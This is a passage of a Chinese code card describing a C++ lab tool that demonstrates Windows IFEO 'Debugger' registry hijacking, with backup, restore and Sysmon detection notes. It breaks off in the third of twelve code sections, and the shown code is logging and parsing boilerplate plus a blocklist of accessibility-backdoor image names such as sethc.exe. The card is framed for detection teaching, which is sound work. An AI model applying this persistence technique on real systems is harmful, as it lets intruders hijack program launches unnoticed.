# IFEO Debugger 劫持（R-C2X-235）

语言/运行时：C++17（MSVC x64，管理员令牌；单文件 `IFEO调试器劫持.cpp`） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`advapi32.lib`、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、系统 `%SystemRoot%\System32\reg.exe` ｜ 前提与权限：管理员令牌（写 `HKLM`）；仅自备隔离测试机，先打快照；`<HOST_EXE>` 为自备宿主程序、`<DEBUGGER_EXE>` 为自备调试器程序，不针对系统程序名 ｜ 动作：`reg export` 备份既有子键（键不存在时写 `[-HKLM\...]` 删除标记）→ `RegSetValueExW` 写 `Debugger=<DEBUGGER_EXE>` 与可选 `UseFilter=1`/`FilterFullPath` → `CreateProcessW` 启动 `<HOST_EXE>`，由系统改为拉起调试器并把原宿主路径附在命令行 → 恢复时 `reg import <BACKUP_REG>` 或 `reg delete ... /v Debugger /f`，并核对值已消失 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<HOST_EXE>`、`<DEBUGGER_EXE>`、`<BACKUP_REG>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-235 的完整可编译 C++17 单文件操作工具，源文件保存为 `IFEO调试器劫持.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**自备隔离测试虚拟机**中演示 Windows 的 Image File Execution Options（IFEO）`Debugger` 值如何把某个可执行映像的启动重定向到另一个程序：当进程以映像名 `demo-host.exe` 启动时，系统读取 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\demo-host.exe` 下的 `Debugger`（`REG_SZ`），改为启动 `Debugger` 指向的程序，并把原宿主路径附在调试器命令行中。工具同时走完“先备份 → 写值 → 触发 → 恢复 → 复验”的闭环，便于在 Sysmon 中观察注册表写入与进程创建/模块加载事件。

工具只有三个模式：`--selftest`（默认，只读检查配置、管理员令牌、IFEO 键状态与备份文件，不写注册表、不启动进程）、`--apply`（管理员：备份原状态 → 写 `Debugger` 与可选过滤值 → 回读校验 → 默认以 `CreateProcessW` 启动宿主演示）、`--restore`（管理员：有备份时 `reg import` 恢复原键，再删除本工具新增的 `Debugger`/`UseFilter`/`FilterFullPath`；无备份时 `reg delete ... /v Debugger /f` 与直接删除值、删除空子键，最后核对 `Debugger` 不存在）。

边界与前提：

- 目标机只能是自备隔离测试虚拟机，操作前打快照并保留 `<BACKUP_REG>`；本机日常使用的主机不得执行。`--apply` 会写 `HKLM`，需要管理员令牌。
- `<HOST_EXE>` 只能是自备或公开测试的常规可执行文件（如 `./host/demo-host.exe`），子键名取其文件名 `demo-host.exe`；程序显式拒绝 `taskmgr.exe`、`sethc.exe`、`utilman.exe`、`osk.exe`、`logonui.exe`、`winlogon.exe`、`lsass.exe` 等系统/辅助功能/核心进程名，也拒绝位于 Windows 目录内的宿主路径。`taskmgr`/`sethc` 等系统映像的 IFEO 劫持会替换任务管理器或登录辅助功能，实际环境会被 ASR/AV 或注册表防护拦截，且可能破坏登录与运维能力，本卡不提供、程序也会拒绝。
- `<DEBUGGER_EXE>` 必须是自备调试器程序的绝对路径（或可解析为绝对路径的带目录路径）；只写文件名时 Windows 会按系统目录解析，本程序在配置校验阶段直接拒绝裸文件名。调试器程序本身、宿主程序本身不在本卡源码内，由读者按“自备程序”准备；卡片只给出操作工具与预期观测，不提交任何二进制样本。
- 工具只写原生 64 位注册表视图（`SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options`）；32 位宿主使用的是 `Wow6432Node` 视图，本卡不写也不测试 32 位宿主。服务进程在 Windows Vista 之后不再按 IFEO `Debugger` 启动（见归档 [debugging-a-service.md](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/上游原文/MicrosoftDocs-win32/desktop-src/Services/debugging-a-service.md) 第 15–19 行）；本卡只演示常规用户态可执行程序的启动路径。
- 不做权限提升、不做签名伪造、不修改系统程序、不针对第三方软件投毒、不写真实域名/公网地址/令牌/凭据/密钥；所有路径与日志只使用回环/本地占位值。`--apply` 拒绝覆盖已存在的 `Debugger` 值，避免误伤既有配置；中途失败不会自动回滚，按“清理与回滚”一节执行 `--restore`。
- 配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法按 [写作规范](../../../../../项目文档/写作规范.md)。机制与检测依据库内 [检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md)、[Windows冷门启动点.md](../../../../../知识库/检测响应/持久化与启动链/命令卡/Windows冷门启动点.md)、[Sysmon IFEO 注册表规则](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_image_file_exec_options.xml) 与 [debugging-a-service.md](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/上游原文/MicrosoftDocs-win32/desktop-src/Services/debugging-a-service.md)。

证据状态：**文档核对**。本卡为静态撰写与文档核对，**未编译、未在实机执行、未改写注册表、未采集 Sysmon 事件**；`UseFilter`/`FilterFullPath` 的生效条件与 `Debugger` 命令行附加格式来自公开资料与系统行为描述，写卡时未在实机复验，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **注册表位置与子键名**。IFEO 位于 `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<映像名>`；子键名必须是可执行文件名（例如 `demo-host.exe`），不是完整路径。程序从 `<HOST_EXE>` 解析全路径后取 basename 作为子键名，并在日志中以映像名标记目标。64 位宿主对应原生 64 位视图；32 位程序走 `HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Image File Execution Options`（Sysmon 规则也同时覆盖两者，见库内 `include_image_file_exec_options.xml` 第 5–6 行）。Vista 起该机制对服务进程不再生效（`debugging-a-service.md` 第 19 行），所以本卡选常规用户态宿主而不是服务。
2. **备份、恢复与 `reg import` 的合并语义**。`--apply` 先查 `Debugger` 值：若已存在任何值就拒绝（`E_VERIFY`），避免覆盖既有劫持或上一次未恢复的状态。原键存在时调用 `%SystemRoot%\System32\reg.exe export "HKLM\...\IFEO\<HOST_EXE>" <BACKUP_REG> /y` 导出原样 `.reg`；原键不存在（本卡常见初始状态）时，`reg export` 会失败，程序改写一个 UTF-16LE 带 BOM 的标记 `.reg`，内容为 `[-HKLM\SOFTWARE\...\Image File Execution Options\<HOST_EXE>]`，表示“应用前此键不存在”。恢复阶段统一先 `reg import <BACKUP_REG>`：标记文件会删除整个自建子键，导出文件会恢复原有值。**易错点**：`reg import` 对已存在的键是合并而不是替换，不会删除本工具新增的 `Debugger`、`UseFilter`、`FilterFullPath` 值；因此 `--restore` 在导入后还会逐项删除这三个值（`Debugger` 走 `reg delete ... /v Debugger /f`，过滤值用 `RegDeleteValueW`），再在子键为空时删键，最后回读确认 `Debugger` 不存在。备份缺失时直接走 `reg delete` 与删除值分支并记 `WARN`。
3. **`Debugger` 值必须是绝对路径**。系统把 `Debugger` 当作程序路径启动；若只写文件名（如 `demo-debugger.exe`），Windows 按系统目录/搜索路径解析，容易启动错误目标或直接失败。本程序在 `prepareConfig` 中拒绝不含目录分隔符与盘符的裸文件名（`E_ARG`），把相对或带目录路径经 `GetFullPathNameW` 归整后写入绝对全路径；写入后立即 `RegQueryValueExW` 回读比较（不区分大小写），不一致按 `E_VERIFY` 退出。若 `<DEBUGGER_EXE>` 文件不存在，`--apply` 在写注册表之前以 `E_VERIFY` 退出，`--selftest` 只记 `file.missing` WARN。
4. **触发与命令行形态**。`--apply` 默认用 `CreateProcessW(<HOST_EXE 全路径>)` 启动宿主；系统检测到 IFEO `Debugger` 后实际创建的是调试器进程，并把原宿主的映像路径附在命令行中（具体引号与参数拼接随系统版本而变，写卡时按行为描述记录、未实机核对）。`CreateProcessW` 返回的进程句柄对应调试器进程；程序等待最多 5 秒仅为让自备调试器写完自己的观测记录，超时表示调试器仍在运行（例如 GUI 调试器），不判失败。自备调试器可用 `GetCommandLineW()` 记录收到的原始宿主路径，或再 `CreateProcessW` 原宿主完成“调试器代为启动”演示；该调试器源码不在本卡内，需要读者自备。
5. **可选 `UseFilter` 与 `FilterFullPath`**。传入 `--use-filter` 时，程序在同一子键写入 `UseFilter`（`REG_DWORD`，值 `1`）与 `FilterFullPath`（`REG_SZ`，取解析后的 `<HOST_EXE>` 绝对全路径），把调试器替换限制为只对该完整路径的宿主生效；不传则只写 `Debugger`。该过滤语义在写卡时按公开资料核对，未实机验证不同 Windows 版本与路径大小写/短文件名下的匹配细节；若过滤值导致异常，先 `--restore` 并核对子键已清空，再改用仅 `Debugger` 的最小步骤复现。
6. **权限、安全边界与失败分支**。写 `HKLM` 需要提升后的管理员令牌：`--apply`/`--restore` 先查 `TokenElevation`，非提升直接退出 4（`E_PERM`）；即使通过检查，`RegCreateKeyExW`/`RegSetValueExW`/`RegDeleteValueW` 返回 `ERROR_ACCESS_DENIED` 也归 4。程序拒绝系统/辅助功能/核心进程名与 Windows 目录下的宿主（`E_ARG`），避免把 `taskmgr.exe`/`sethc.exe` 等变成登录或任务管理器替换；此类目标在真实环境还会被 ASR/AV 行为监控与注册表保护拦截，本卡只作为检测教学，不提供绕过方案。`--apply` 中途失败（例如 `RegSetValueExW` 被拒）不会自动回滚，须按收尾步骤执行 `--restore` 或 `reg import <BACKUP_REG>` 并核对。
7. **`reg.exe` 的调用方式**。备份、导入与 `reg delete` 都通过 `GetSystemDirectoryW` 拼出 `%SystemRoot%\System32\reg.exe` 绝对路径，再以 `CreateProcessW` + `CREATE_NO_WINDOW` 直接启动，不经过 shell，也不从 `PATH` 搜索，避免路径劫持或被同名程序替换；参数整体加引号，等待 15 秒超时后终止子进程并返回 `E_TIMEOUT`（退出 2），非零退出码转 `E_INTERNAL`（退出 2）。`reg export` 后核对备份文件存在且字节数大于 0，空文件按 `E_VERIFY` 拒绝。
8. **本卡不包含的部分**。不提供宿主程序与调试器程序的源码、不自动生成 `.reg` 恢复内容以外的样本、不修改 `Wow6432Node`、不触碰服务、不链接任何 C2 通道；程序仅演示持久化机制与检测观测面，防御视角的要点见“对应检测观测”与“清理与回滚”。日志只写程序自产 JSON Lines，不等同于系统遥测；真实取证需以 Sysmon/EDR 事件为准。

## 配置、占位符与日志

只列本卡用到的占位符：D02 已有的 `<CONFIG_FILE>`、`<LOG_LEVEL>`、`<HOST_EXE>`，以及按 D02 命名规则在卡内声明的 `<DEBUGGER_EXE>`、`<BACKUP_REG>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。本卡不设 `<REG_PATH>`：注册表基路径固定为 IFEO，子键名由 `<HOST_EXE>` 文件名派生，避免误配到任意 `HKLM` 路径。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键与尾随内容；未知字段只记 WARN 键名 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不写 |
| `<HOST_EXE>`（D02 2.4） | path，默认 `./host/demo-host.exe`；≤260 字符；自备宿主 PE | `host_exe` | `CSKF_HOST_EXE` | `CSKF_HOST_EXE_DEFAULT` | `--host-exe` | 自备宿主路径；解析为全路径后取文件名作为 IFEO 子键名，必须是 `.exe`、不在 Windows 目录、不在系统映像黑名单 |
| `<DEBUGGER_EXE>`（本卡新增） | path，默认 `C:\lab\persist\demo-debugger.exe`；≤260 字符；自备调试器程序，须为绝对路径或带目录路径 | `debugger_exe` | `CSKF_DEBUGGER_EXE` | `CSKF_DEBUGGER_EXE_DEFAULT` | `--debugger-exe` | 写入 `Debugger` 的 `REG_SZ` 值（写回解析后的绝对全路径）；拒绝裸文件名、拒绝黑名单映像名；`--apply` 要求文件存在 |
| `<BACKUP_REG>`（本卡新增） | path，默认 `./backup/host-ifeo.reg`；≤260 字符；父目录不存在时 `--apply` 创建 | `backup_reg` | `CSKF_BACKUP_REG` | `CSKF_BACKUP_REG_DEFAULT` | `--backup-reg` | `.reg` 备份/恢复文件：原键存在时为 `reg export` 输出，原键不存在时为 `[-HKLM\...]` 删除标记；不提交入库 |

本卡自有命令行选项：`--apply`（备份 + 写值 + 默认启动宿主）、`--restore`（导入备份或删除值并核对）、`--selftest`（默认，只读检查）、`--use-filter`（仅 `--apply`，同时写 `UseFilter=1` 与 `FilterFullPath`）、`--no-launch`（仅 `--apply`，只写值不启动宿主）、`--help`。合并顺序：命令行 > `CSKF_*` 环境变量（空串视为未设置）> JSON 字段 > 编译期默认宏。错误分类：未知参数、缺值、模式冲突、`log_level` 非枚举、路径长度或格式/黑名单/裸文件名违规、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB（`E_JSON`）或已知字段非字符串（`E_VERIFY`）退出 3；配置读取权限被拒、非管理员令牌、注册表访问被拒、`CreateProcessW` 权限拒绝退出 4（`E_PERM`）；`reg.exe` 启动/执行失败、备份标记写失败、其他系统错误与未预期异常退出 2（`E_INTERNAL` 或 `E_TIMEOUT`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "host_exe": "./host/demo-host.exe",
  "debugger_exe": "C:\\lab\\persist\\demo-debugger.exe",
  "backup_reg": "./backup/host-ifeo.reg",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；`debugger_exe` 必须是实际存在的自备绝对路径（JSON 中反斜杠写作 `\\`）；默认配置不存在时跳过 JSON 层并记 `config.default_missing` WARN。
检测/噪声：读取配置只产生对配置文件的读访问（可能留下文件审计记录），不改注册表、不启动进程；`config.loaded` 只记路径字符串与级别，不打印文件原文。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `ifeopersist`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（用于备份文件字节数）。事件名：`config.load`、`config.unknown_field`、`config.default_missing`、`config.loaded`、`file.missing`、`selftest.begin`、`admin.check`、`registry.state`、`selftest.ok`、`apply.begin`、`backup.begin`、`backup.ok`、`backup.overwrite`、`backup.absent_marker`、`reg.write.ok`、`filter.write`、`reg.verify.ok`、`launch.begin`、`launch.ok`、`launch.skipped`、`apply.ok`、`restore.begin`、`restore.import.ok`、`restore.no_backup`、`restore.delete.ok`、`restore.delete.skipped`、`restore.filter.cleaned`、`restore.key.deleted`、`restore.verify.ok`、`fatal`。这些是**操作工具自产日志**，不是系统遥测，也不等同于 Sysmon 事件。

一条虚构的成功流程日志示例（时间戳为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"ifeopersist","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=./host/demo-host.exe debugger=C:\\lab\\persist\\demo-debugger.exe backup=./backup/host-ifeo.reg log_level=INFO json_loaded=true"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"ifeopersist","event":"backup.absent_marker","session_id":"","task_id":"","rc":0,"msg":"target key absent; wrote delete marker for restore","bytes":128}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"ifeopersist","event":"reg.write.ok","session_id":"","task_id":"","rc":0,"msg":"Debugger value written for demo-host.exe"}
{"ts":"2026-12-23T08:00:00.400Z","level":"INFO","component":"ifeopersist","event":"launch.ok","session_id":"","task_id":"","rc":0,"msg":"host launch returned: debugger process exited, exit_code=0"}
{"ts":"2026-12-23T08:00:00.420Z","level":"INFO","component":"ifeopersist","event":"apply.ok","session_id":"","task_id":"","rc":0,"msg":"IFEO apply completed; run --restore before cleanup"}
{"ts":"2026-12-23T08:00:05.000Z","level":"INFO","component":"ifeopersist","event":"restore.verify.ok","session_id":"","task_id":"","rc":0,"msg":"IFEO restore verified: Debugger absent"}
```

条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、映像名、状态 0/1 与退出码，不写凭据、令牌或内存地址；真实检测以 Sysmon 13/12/1/7 为准。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 只读检查通过；`--apply` 备份、写值、回读与启动（或 `--no-launch` 跳过）全部成功；`--restore` 导入/删除并核对 `Debugger` 不存在 |
| 1 | `E_ARG` | 未知参数或缺值；`--apply` 与 `--restore` 同用或与 `--selftest` 冲突；`--use-filter`/`--no-launch` 未配 `--apply`；`log_level` 非枚举；路径空或超 260 字符；`host_exe`/`debugger_exe` 非 `.exe` 或命中黑名单；`host_exe` 位于 Windows 目录；`debugger_exe` 为裸文件名；显式 `--config`/`CSKF_CONFIG` 不存在或指向目录 |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 配置读取非常见 I/O 失败；系统 `reg.exe` 找不到或启动失败；`reg export`/`reg import`/`reg delete` 返回非 0；备份标记或备份目录写入失败；`reg.exe` 等待超时（`E_TIMEOUT`）；注册表 API 非权限类失败；`CreateProcessW(host)` 非权限失败；`main` 未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 或尾随内容（`E_JSON`）；已知 JSON 字段非字符串、注册表值非 `REG_SZ`、`apply` 时宿主/调试器文件缺失、已存在 `Debugger` 值、`reg export` 后备份文件缺失或为空、写入后回读不一致、`restore` 后 `Debugger` 仍存在、非 x64 构建（`E_VERIFY`） |
| 4 | `E_PERM` | 非提升管理员令牌执行 `--apply`/`--restore`；`RegCreateKeyExW`/`RegSetValueExW`/`RegDeleteValueW`/`RegDeleteKeyW`/`RegOpenKeyExW` 返回 `ERROR_ACCESS_DENIED`；`CreateProcessW` 返回 `ERROR_ACCESS_DENIED`；配置文件或备份标记文件访问被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS IFEO调试器劫持.cpp advapi32.lib kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `IFEO调试器劫持.exe`，编译产物不提交）。

校验：`IFEO调试器劫持.exe --selftest --host-exe .\host\demo-host.exe --debugger-exe C:\lab\persist\demo-debugger.exe --backup-reg .\backup\host-ifeo.reg`（只读检查，期望 `stdout` 输出 `selftest ok: image=demo-host.exe key_exists=0 debugger_present=0 backup_file=0 admin=... writes=0` 且退出 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；本卡未编译、未运行，上述为预期结果而非实测输出）。

## 代码单元

源码按职责分为 12 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；同一文件 `IFEO调试器劫持.cpp` 的各段按源码顺序拼合（去掉各块首行 `// IFEO调试器劫持.cpp 第 n/12 段` 注释）即得可由 `构建：`/`校验：` 处理的单文件程序。第 1–3 段为声明、日志与 JSON 解析，第 4–6 段为参数与配置/路径校验，第 7–9 段为注册表、`reg.exe`、启动与自检，第 10–12 段为应用、恢复与入口。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，写意图、约束与失败走向。

### 1. 文件头、常量、受控错误与全局状态

本段给出 `IFEO调试器劫持.cpp` 的用途注释、编译宏与头文件集合、IFEO 基路径与系统映像黑名单常量、`CardError` 错误类型和日志阈值全局变量。`CardError` 把 D02 退出码与短码携带到 `main` 统一记 `fatal`；源文件只保存工具逻辑，不包含宿主或调试器程序。

```cpp
// IFEO调试器劫持.cpp 第 1/12 段：文件头、常量、受控错误与全局状态
// IFEO Debugger 劫持 —— R-C2X-235 源文件头；仅在自备隔离测试机以管理员令牌运行。
// 用途：备份既有 IFEO 子键 → 写 Debugger（可选 UseFilter/FilterFullPath）→
//       以 CreateProcessW 启动自备宿主，观察系统改用自备调试器并附加原宿主路径；
//       恢复时导入备份或 reg delete 删除 Debugger 并核对已消失。
// 输入：--config/CSKF_CONFIG（D02 四层配置）、--host-exe、--debugger-exe、--backup-reg、
//       --log-level、--apply、--restore、--selftest、--use-filter、--no-launch。
// 依赖：Windows SDK 10.0.22621、advapi32.lib、kernel32.lib、MSVC 19.3x x64、系统 reg.exe。
// 输出：stderr 上 JSON Lines 日志（D02 第 4 节），stdout 上 selftest/help 摘要；退出码 0–4。
// 边界：不针对 taskmgr/sethc 等系统映像名；不写真实凭据与公网地址；不自动回滚失败。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：TokenElevation 等令牌结构可用
#endif
#include <windows.h>
#include <winreg.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <string>
#include <utility>
#include <vector>
namespace {
// IFEO 注册表基路径：子键名必须是目标映像文件名（如 demo-host.exe），不是完整路径
constexpr wchar_t kIfeoBase[] = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options";
// 配置 JSON 上限对齐 D02（1 MiB）；路径长度上限在 prepareConfig 中按 260 字符检查
constexpr DWORD kMaxCfgBytes = 1048576;
// 禁止设置的映像名（小写）：任务管理器、辅助功能登录后门与核心系统进程
const wchar_t* const kBlockedImages[] = {
    L"taskmgr.exe", L"sethc.exe", L"utilman.exe", L"osk.exe", L"magnify.exe",
    L"narrator.exe", L"displayswitch.exe", L"atbroker.exe", L"consent.exe",
    L"logonui.exe", L"winlogon.exe", L"lsass.exe", L"csrss.exe", L"smss.exe",
    L"services.exe", L"svchost.exe", L"explorer.exe", L"msiexec.exe"
};
// CardError：携带 D02 退出码（0–4）、短码与详情，由 main 统一写 fatal 日志
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};
int g_logLevel = 1;  // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```

条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，加 `advapi32.lib` 链接注册表 API；头文件宏在包含 `windows.h` 前定义。
检测/噪声：无独立行为，随主流程（配置加载、注册表操作与进程启动）触发；本段只有编译期声明与静态存储，不产生文件、注册表或进程事件。

### 2. 日志级别、JSON Lines 输出与 UTF-8 校验

本段实现 `stderr` 上的 D02 JSON Lines 日志与基础转换：`levelOf` 解析级别名，`jsonEscape` 转义消息，`utcNow` 生成 UTC 毫秒时间戳，`emitLog` 按 `g_logLevel` 过滤并输出固定字段行，`toWide`/`toAnsi` 服务 ANSI 与 UTF-16 路径互转，`winErr` 格式化错误码，`validUtf8` 在 JSON 解析前按 RFC 3629 校验配置文本。

```cpp
// IFEO调试器劫持.cpp 第 2/12 段：日志级别、JSON Lines 输出、宽字符辅助与 UTF-8 校验
// levelOf：把级别名映射为 0..3 阈值；输入为配置值或常量，返回 -1 表示非法枚举
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符，输出不含外层引号
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：取系统时钟生成 RFC 3339 UTC 毫秒时间戳（带 Z），供 JSON Lines 的 ts 字段使用
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
                  std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000);
    std::tm utc{}; gmtime_s(&utc, &sec);
    char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：按 D02 第 4 节写单行 JSON Lines 到 stderr；低于 g_logLevel 丢弃，写失败不影响流程
void emitLog(int lvl, const char* levelName, const char* event, int rc,
             const std::string& msg, const char* err = nullptr, long long bytes = -1) {
    if (lvl < g_logLevel) return;  // 阈值过滤，避免 DEBUG 细节淹没关键记录
    // 固定字段每行必出：component 固定 ifeopersist，session_id/task_id 恒为空串
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"ifeopersist\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    // 可选 err 只在提供时输出，同样限长并转义
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    // 可选 bytes 只在非负时输出，用于备份文件字节数等
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    std::fprintf(stderr, "%s\n", (line + "}").c_str());
    std::fflush(stderr);
}
// toWide：把 argv/配置中的 ANSI 代码页字符串转为 UTF-16；空串或转换失败返回空串
std::wstring toWide(const char* s) {
    if (!s || !*s) return {};
    int n = MultiByteToWideChar(CP_ACP, 0, s, -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s, -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1));  // 去掉结尾 NUL
    return w;
}
// toAnsi：把 UTF-16 路径或映像名转回 ANSI 供日志与摘要输出；失败返回空串
std::string toAnsi(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_ACP, 0, w.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_ACP, 0, w.c_str(), -1, &s[0], n, nullptr, nullptr);
    s.resize(static_cast<size_t>(n - 1));
    return s;
}
// winErr：把 Win32 / LSTATUS 错误码格式化为十进制文本，避免 FormatMessage 的本地化差异
std::string winErr(DWORD e) {
    char b[64]; std::snprintf(b, sizeof(b), "Win32 error %lu", static_cast<unsigned long>(e));
    return b;
}
// validUtf8：按 RFC 3629 逐码点校验输入字节串；截断、过长编码、越界或代理区码点返回 false
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接跳过
        // 按首字节高位确定 2/3/4 字节序列长度，其余首字节模式非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 :
                   (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;  // 首字节非法或剩余不足
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须形如 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码、超过 U+10FFFF 与 UTF-16 代理区
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) ||
            (n == 4 && cp < 0x10000) || cp > 0x10FFFF ||
            (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
```

条件：见卡头前提；本段另需可写 `stderr`（写失败被忽略，不影响退出码）；默认日志级别 `INFO` 在 `loadConfig` 中按四层配置更新。
检测/噪声：无独立行为，随主流程触发；`emitLog` 产生程序自产 `stderr` JSON Lines，不写配置原文、凭据或载荷，不等同于系统遥测。

### 3. 最小严格 JSON 对象解析器

本段以 `MiniJson` 实现 RFC 8259 子集的单遍递归下降解析器：只提取顶层四个字符串字段（`host_exe`、`debugger_exe`、`backup_reg`、`log_level`）并记录顶层键名，其余值只做语法校验；顶层必须是对象、拒绝重复键与尾随内容，已知字段非字符串置 `badType` 供上层归 `E_VERIFY`。

```cpp
// IFEO调试器劫持.cpp 第 3/12 段：最小严格 JSON 对象解析器
// MiniJson：RFC 8259 子集递归下降解析器，只提取四个字符串字段并记录顶层键名
struct MiniJson {
    const std::string& s;
    size_t p = 0;
    int depth = 0;
    bool badType = false, topObject = false;
    bool hasHost = false, hasDebugger = false, hasBackup = false, hasLevel = false;
    std::string hostExe, debuggerExe, backupReg, logLevel;
    std::vector<std::string> keys;
    explicit MiniJson(const std::string& t) : s(t) {}
